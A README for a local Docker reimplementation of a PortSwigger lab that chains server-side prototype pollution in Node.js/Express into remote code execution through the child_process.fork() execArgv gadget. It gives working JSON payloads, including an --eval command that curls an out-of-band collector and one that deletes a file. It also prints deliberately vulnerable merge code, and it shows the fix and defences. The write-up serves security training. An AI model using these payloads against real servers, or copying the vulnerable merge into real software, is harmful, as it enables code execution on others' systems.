# Lab: Remote code execution via server-side prototype pollution

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Node.js/Express + Docker)
>
> **Objective:** pollute `Object.prototype` through the JSON merge behind `POST /my-account/change-address`, then ride the `child_process.fork()` **`execArgv`** gadget used by the admin panel's maintenance jobs to execute `rm /home/carlos/morale.txt`.
>
> **Account:** `wiener:peter` — this lab grants you escalated privileges (admin) up front, so the whole exercise is about the RCE gadget.

A white-box recreation of the same blog-style app as the official lab: an address form whose flat JSON body is merged into the user object with an unfiltered recursive merge (the **pollution source**), and an admin panel that runs "maintenance jobs" by forking job scripts (the **RCE sink**). A tiny local collector stands in for Burp Collaborator.

---

## 1. TL;DR — run it

```bash
docker compose up -d --build
```

| Site | URL | Role |
|---|---|---|
| Vulnerable lab | http://localhost:4700 | attack this one (`server.js`) |
| Secure variant | http://localhost:4701 | fixed build (`secure-server.js`) — payloads are inert |
| OOB collector | http://localhost:4702/logs | Burp Collaborator stand-in (records any method + path; `/reset` clears) |

Credentials: `wiener:peter`.

```bash
py tests\verify_rce.py   # full chain, plain Python (stdlib only)
```

> ⚠ Version pins are **load-bearing** (verified empirically): `node:14-alpine` + `express 4.17.1` exactly. On Node 20 / Express 4.21+ both gadgets used here are patched and the lab is *not* solvable — that is itself the lesson. Pollution lives in process memory: `docker compose restart lab` resets it (a restart also keeps the deleted `morale.txt` deleted; the verify script restores it so the chain is replayable).

---

## 2. The challenge

The lab teaches the full server-side prototype pollution lifecycle: **detect → pollute → weaponize**.

1. **Detection first.** You cannot see the server's memory, so you prove pollution with a side effect you *can* see. Express resolves the `json spaces` setting through the prototype chain, so polluting `Object.prototype["json spaces"]` makes every `res.json()` response come back pretty-printed with that indent width.
2. **Then find a sink.** The admin panel runs maintenance jobs (`db-cleanup`, `fs-cleanup`) by calling `child_process.fork()` for each job script. Node's `fork()` normalises a missing `options` argument to a fresh `{}` and then reads `options.execArgv` **through the prototype chain**. Pollute `Object.prototype.execArgv = ["--eval=<code>"]` and every forked child evaluates `<code>` at startup *instead of running the job script* — arbitrary code execution in a child process.
3. **Prove it out-of-band, then exploit.** First point the `--eval` at the collector (the Burp Collaborator step) to prove the code really runs; then swap the payload for `rm /home/carlos/morale.txt`.

The tell-tale of the official lab is reproduced exactly: after the `execArgv` pollution, **the maintenance jobs report that they have both failed** — because the `--eval` code replaced the job script, so the child never sends the IPC "success" message — while the payload quietly executed anyway.

---

## 3. Step-by-step solution (mirrors the official one)

1. Log in with `wiener:peter`, open **My account** and update the address once in the browser — Burp shows the form POSTs flat JSON to `/my-account/change-address`.
2. Open the **admin panel** — it exposes *Run maintenance jobs* with two checkboxes (`db-cleanup`, `fs-cleanup`). Send the `POST /admin/jobs` request and observe both jobs run successfully.
3. **Detection gadget.** Send the change-address request with a raw body that pollutes `json spaces`:

```json
{"address_line_1":"X","__proto__":{"json spaces":10}}
```

   The JSON response comes back indented with 10 spaces — `Object.prototype` is polluted. (No input filter in this lab: `__proto__` works directly.)

4. **RCE probe (the Burp Collaborator step, against the local collector).** Pollute `execArgv` with a payload that curls the collector:

```json
{"address_line_1":"X","__proto__":{"execArgv":["--eval=require('child_process').execSync('curl -d execargv-rce-confirmed http://collector:8888/execargv')"]}}
```

   Then send `POST /admin/jobs` again. Notice that **these have both failed this time** — the job scripts never ran. Check the collector at http://localhost:4702/logs: it recorded `POST /execargv` with body `execargv-rce-confirmed`, proving your code executed inside the forked job process.

5. **Exploit.** Swap the payload for the deletion and re-run the jobs:

```json
{"address_line_1":"X","__proto__":{"execArgv":["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]}}
```

   The jobs "fail" again — but `/home/carlos/morale.txt` is gone. Reload the home page: the **Solved** banner appears. (The verify script additionally proves it with `docker exec pp-rce-lab ls /home/carlos/` — the directory is empty.)

Raw transcript of the whole chain, captured live: [evidence/raw-rce-transcript.txt](evidence/raw-rce-transcript.txt).

> ⚠ Why the jobs "fail": with `--eval` injected, the forked child evaluates the payload at startup and never executes the job script, so the IPC `{task, success:true}` message never arrives and the runner marks the job as failed. This matches the official lab, where the jobs fail while the payload still runs — do not let the "failed" status fool you into thinking the pollution did not work.

---

## 4. White-box: the vulnerable code

Everything below is in [`server.js`](server.js). The **source** — the unfiltered recursive merge (verbatim):

```js
function isMergeable(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function merge(dst, src) {
  for (const k of Object.keys(src)) {
    if (isMergeable(src[k])) { dst[k] = dst[k] || {}; merge(dst[k], src[k]); }
    else { dst[k] = src[k]; }
  }
}

app.post('/my-account/change-address', (req, res) => {
  ...
  merge(user, req.body);   // ⚠ "__proto__" is just another key here
  res.json({ ... });       // JSON response = the json-spaces detection sink
});
```

Why it pollutes: `express.json()` keeps a raw `"__proto__"` key as an **own data property** (JSON.parse semantics — the setter is never invoked). In the merge, `k = "__proto__"`, `isMergeable(src[k])` is true, and `dst[k] = dst[k] || {}` resolves `dst["__proto__"]` to `dst`'s prototype — `Object.prototype` — which is then passed as the destination of the recursion. The attacker's keys land on `Object.prototype` itself. The `dst[k] = dst[k] || {}` pattern is exactly what turns a prototype-chain lookup into a global write primitive.

The **sink** — the maintenance-job runner (verbatim core):

```js
function runJob(task) {
  ...
  child = fork(path.join(__dirname, 'jobs', task + '.js'));  // ⚠ NO options object
  ...
  child.on('message', (msg) => { finish(true, ...); });      // IPC success message
  child.on('exit', (code) => { finish(false, ...); });       // no message -> failed
}
```

`fork(path)` normalises the missing `options` to a fresh `{}` and then reads `options.execArgv` through the prototype chain, so the polluted `Object.prototype.execArgv` becomes the argv of the forked child: `node --eval=<your code> /app/jobs/<task>.js ...`. The `--eval` code runs instead of the script.

Data flow of the attack:

```
attacker
   │  POST /my-account/change-address
   │  {"__proto__":{"execArgv":["--eval=require('child_process')..."]}}
   ▼
merge(user, req.body)
   └─ dst["__proto__"] || {}  ->  Object.prototype        (SOURCE: pollution)
   ▼
POST /admin/jobs  ->  runJob(task)
   └─ fork('/app/jobs/db-cleanup.js')                     (SINK: no options object)
        └─ options.execArgv  ->  Object.prototype.execArgv (prototype-chain read)
             └─ child argv: node --eval=<payload> /app/jobs/db-cleanup.js
                  ├─ payload executes (curl the collector / rm the file)
                  └─ job script never runs -> no IPC message -> "failed"
```

Two independent lookups make the version pins load-bearing (verified empirically, see §1):

| Lookup | Works on | Patched in |
|---|---|---|
| `res.json()` resolving the `json spaces` setting through `Object.prototype` | express 4.17.1 | express 4.21+ |
| `fork()` resolving `options.execArgv` through the prototype chain | node 14.21.3 | node 20+ |

---

## 5. Root cause & fixes

Root cause: **user-controlled keys were merged into objects with prototype-chain writes** — arbitrary keys, no allowlist, no `__proto__` rejection. The fix belongs at the source: [`secure-server.js`](secure-server.js) (port **4701**) copies only the known address fields:

```js
const ADDRESS_FIELDS = ['address_line_1', 'address_line_2', 'city', 'postcode', 'country'];

function updateAddress(user, body) {
    for (const field of ADDRESS_FIELDS) {
        if (typeof body[field] === 'string') {
            user[field] = body[field];
        }
    }
}
```

What changes, observably:

| Attack input | Vulnerable (4700) | Fixed (4701) |
|---|---|---|
| `{"__proto__":{"json spaces":10}}` | response pretty-printed (pollution) | response stays compact |
| `{"__proto__":{"execArgv":["--eval=...curl..."]}}` + run jobs | jobs "fail", collector hit (**RCE**) | jobs succeed, no collector hit |

Defence in depth, per PortSwigger's [Preventing vulnerabilities](https://portswigger.net/web-security/prototype-pollution/preventing) guidance for prototype pollution:

- Reject `__proto__` / `constructor` / `prototype` keys at the edge (or better: never merge arbitrary keys — allowlist, as here).
- Use `Map` instead of plain objects for keyed stores; use `Object.create(null)` for dictionaries.
- Validate untrusted input against a schema before it touches internal objects.
- Keep runtime dependencies current — the exact gadgets in this lab (`json spaces`, `execArgv`) are patched in modern Node.js and Express, which is why this image pins the old versions deliberately.

---

## 6. Learning checklist

- [ ] Explain why `express.json()` keeps `"__proto__"` as an own data property, and why that matters for the merge.
- [ ] Explain how the `dst[k] = dst[k] || {}` merge pattern writes onto `Object.prototype`.
- [ ] Use the `json spaces` gadget to detect server-side pollution through a visible response change.
- [ ] Explain why `fork()` with no options object resolves `execArgv` through the prototype chain.
- [ ] Explain why the maintenance jobs "fail" while the payload still executes.
- [ ] Chain pollution → OOB proof (collector) → file deletion, and verify it in the filesystem, not just in the UI.
- [ ] Show that the allowlist merge in `secure-server.js` makes both the detection gadget and the RCE gadget inert.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Remote code execution via server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-remote-code-execution-via-server-side-prototype-pollution). See also: [Server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side) · [Preventing prototype pollution](https://portswigger.net/web-security/prototype-pollution/preventing).*
